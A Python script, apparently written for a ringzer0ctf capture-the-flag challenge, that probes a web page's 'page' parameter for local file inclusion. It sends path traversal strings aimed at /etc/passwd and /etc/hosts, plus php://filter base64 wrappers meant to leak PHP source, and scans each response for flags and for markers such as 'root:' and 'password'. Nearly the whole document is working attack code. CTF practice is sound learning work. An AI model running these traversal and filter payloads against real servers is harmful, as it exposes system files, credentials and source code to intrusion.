#!/usr/bin/env python3
import re
import sys
from urllib.parse import urlencode
from urllib.request import Request, urlopen


BASE = "http://challenges.ringzer0ctf.com:10075/"


def fetch(page: str) -> tuple[int, str]:
    url = BASE + "?" + urlencode({"page": page})
    req = Request(url, headers={"User-Agent": "ctf-recon/1.0"})
    with urlopen(req, timeout=4) as r:
        data = r.read().decode("utf-8", "replace")
        return r.status, data


def summarize(label: str, page: str) -> None:
    try:
        status, text = fetch(page)
    except Exception as exc:
        print(f"=== {label} :: {page} :: ERROR {exc}", flush=True)
        return
    flags = re.findall(r"FLAG-[A-Za-z0-9_{}:;.,@#%+=/!$^*()\\[\\]\\-]+", text)
    print(f"=== {label} :: {page} :: HTTP {status} :: {len(text)} bytes", flush=True)
    if flags:
        print("FLAGS:", " ".join(flags), flush=True)
    for needle in ("root:", "www-data", "include", "failed", "Warning", "password", "FLAG-"):
        if needle in text:
            print(f"contains {needle!r}", flush=True)
    snippet = re.sub(r"\s+", " ", text)[:500]
    print(snippet, flush=True)


def main() -> int:
    candidates = [
        "lorem.php",
        "index.php",
        "php://filter/convert.base64-encode/resource=index.php",
        "/etc/passwd",
        "../../../../../../etc/passwd",
        "../../../../../../etc/hosts",
        "../../../../../../var/www/html/index.php",
        "php://filter/convert.base64-encode/resource=../../../../../../var/www/html/index.php",
    ]
    for c in candidates:
        summarize("candidate", c)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
